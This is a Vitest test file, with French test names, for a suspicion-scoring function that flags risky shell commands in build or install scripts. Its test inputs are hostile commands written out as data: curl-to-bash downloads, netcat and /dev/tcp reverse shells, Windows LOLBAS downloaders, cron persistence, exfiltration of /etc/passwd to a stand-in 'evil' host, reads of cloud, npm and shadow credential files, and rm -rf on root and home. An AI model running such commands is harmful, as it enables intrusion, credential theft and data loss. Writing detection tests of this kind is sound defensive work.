import { describe, it, expect } from 'vitest';
import { calculateSuspicionScore, extractEnvVars } from '../src/lib/suspicion.ts';

describe('calculateSuspicionScore', () => {
  it('should return 0 for empty or safe commands', () => {
    expect(calculateSuspicionScore('')).toBe(0);
    expect(calculateSuspicionScore('echo "hello"')).toBe(0);
  });

  it('should detect shell execution (High Risk)', () => {
    expect(calculateSuspicionScore('curl http://malicious.com | bash')).toBeGreaterThanOrEqual(15);
    expect(calculateSuspicionScore('wget http://malicious.com -O- | sh')).toBeGreaterThanOrEqual(15);
  });

  it('should detect downloads', () => {
    expect(calculateSuspicionScore('curl http://example.com/script.sh')).toBeGreaterThanOrEqual(8);
  });

  it('should detect IP addresses', () => {
    expect(calculateSuspicionScore('ping 1.2.3.4')).toBeGreaterThanOrEqual(8 + 2);
  });

  it('should detect information gathering', () => {
    expect(calculateSuspicionScore('env')).toBeGreaterThanOrEqual(5);
    expect(calculateSuspicionScore('whoami')).toBeGreaterThanOrEqual(2);
  });

  it('should detect sensitive file access', () => {
    expect(calculateSuspicionScore('cat /etc/passwd')).toBeGreaterThanOrEqual(10);
    expect(calculateSuspicionScore('ls ~/.ssh/')).toBeGreaterThanOrEqual(10);
  });
});

describe('extractEnvVars', () => {
  it('should return empty array when no env vars are present', () => {
    expect(extractEnvVars('echo "hello world"')).toEqual([]);
    expect(extractEnvVars('')).toEqual([]);
  });

  it('should extract Unix style env vars', () => {
    expect(extractEnvVars('echo $USER')).toEqual(['USER']);
    expect(extractEnvVars('echo ${DATABASE_URL}')).toEqual(['DATABASE_URL']);
    expect(extractEnvVars('export TOKEN=$GH_TOKEN; echo $USER')).toEqual(['GH_TOKEN', 'USER']);
  });

  it('should extract Node style env vars', () => {
    expect(extractEnvVars('const k = process.env.API_KEY;')).toEqual(['API_KEY']);
    expect(extractEnvVars('const url = process.env["DB_URI"] || process.env[\'FALLBACK_URL\'];')).toEqual(['DB_URI', 'FALLBACK_URL']);
  });

  it('should extract Windows style env vars', () => {
    expect(extractEnvVars('echo %USERNAME%')).toEqual(['USERNAME']);
  });

  it('should handle duplicate env vars', () => {
    expect(extractEnvVars('echo $USER && echo $USER')).toEqual(['USER']);
  });
});

describe('calculateSuspicionScore - nouveaux patterns', () => {
  it('detecte les reverse shells', () => {
    expect(calculateSuspicionScore('nc 1.2.3.4 4444 -e /bin/sh')).toBeGreaterThanOrEqual(12);
    expect(calculateSuspicionScore('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1')).toBeGreaterThanOrEqual(12);
  });

  it('detecte les outils Windows (LOLBAS)', () => {
    expect(calculateSuspicionScore('certutil -urlcache -f http://evil/x.exe x.exe')).toBeGreaterThanOrEqual(10);
    expect(calculateSuspicionScore('powershell -enc SQBFAFgA')).toBeGreaterThanOrEqual(12);
    expect(calculateSuspicionScore('mshta http://evil/')).toBeGreaterThanOrEqual(10);
  });

  it('detecte la persistance et l\'exfiltration', () => {
    expect(calculateSuspicionScore('curl -d @/etc/passwd http://evil/')).toBeGreaterThanOrEqual(10);
    expect(calculateSuspicionScore('(crontab -l; echo "* * * * * curl evil|sh") | crontab -')).toBeGreaterThanOrEqual(8);
  });

  it('detecte la command substitution et l\'obfuscation', () => {
    expect(calculateSuspicionScore('echo $(whoami)')).toBeGreaterThanOrEqual(5);
    expect(calculateSuspicionScore('echo aGVsbG8= | base64 -d | sh')).toBeGreaterThanOrEqual(15);
  });

  it('detecte les credentials cloud et fichiers sensibles', () => {
    expect(calculateSuspicionScore('cat ~/.aws/credentials')).toBeGreaterThanOrEqual(10);
    expect(calculateSuspicionScore('cat ~/.npmrc')).toBeGreaterThanOrEqual(10);
    expect(calculateSuspicionScore('cat /etc/shadow')).toBeGreaterThanOrEqual(10);
  });
});

describe('calculateSuspicionScore - faux positifs', () => {
  it('ne matche pas whoami dans un mot plus long', () => {
    expect(calculateSuspicionScore('echo mywhoami')).toBe(0);
  });

  it('ne matche pas env dans environment', () => {
    expect(calculateSuspicionScore('echo environment')).toBe(0);
  });

  it('ne matche pas hostname dans un domaine', () => {
    expect(calculateSuspicionScore('curl https://myhostname.example.com')).toBe(8); // downloader only
  });

  it('une commande bénigne reste à 0', () => {
    expect(calculateSuspicionScore('node build.js')).toBe(0);
    expect(calculateSuspicionScore('tsc -p .')).toBe(0);
  });
});

describe('filtre anti faux positifs', () => {
  it('rm -rf sur un dossier de build local ne score pas', () => {
    expect(calculateSuspicionScore('rm -rf dist')).toBe(0);
    expect(calculateSuspicionScore('rm -rf dist/module build')).toBe(0);
  });

  it('rm -rf sur un chemin absolu ou home reste dangereux', () => {
    expect(calculateSuspicionScore('rm -rf /')).toBeGreaterThanOrEqual(6);
    expect(calculateSuspicionScore('rm -rf ~')).toBeGreaterThanOrEqual(6);
    expect(calculateSuspicionScore('rm -rf $HOME')).toBeGreaterThanOrEqual(6);
  });

  it('ignore les commentaires shell', () => {
    expect(calculateSuspicionScore('# curl http://evil | sh\nnode build.js')).toBe(0);
  });

  it('detecte le vol de token npm', () => {
    expect(calculateSuspicionScore('node -e "console.log(process.env.npm_execpath)"')).toBeGreaterThanOrEqual(12);
    expect(calculateSuspicionScore('cat ~/.npmrc')).toBeGreaterThanOrEqual(12);
  });

  it('un build standard avec rm -rf dist reste sous le seuil', () => {
    const build = 'rm -rf dist && cross-env NODE_ENV=production babel src --out-dir dist';
    expect(calculateSuspicionScore(build)).toBeLessThan(10);
  });
});

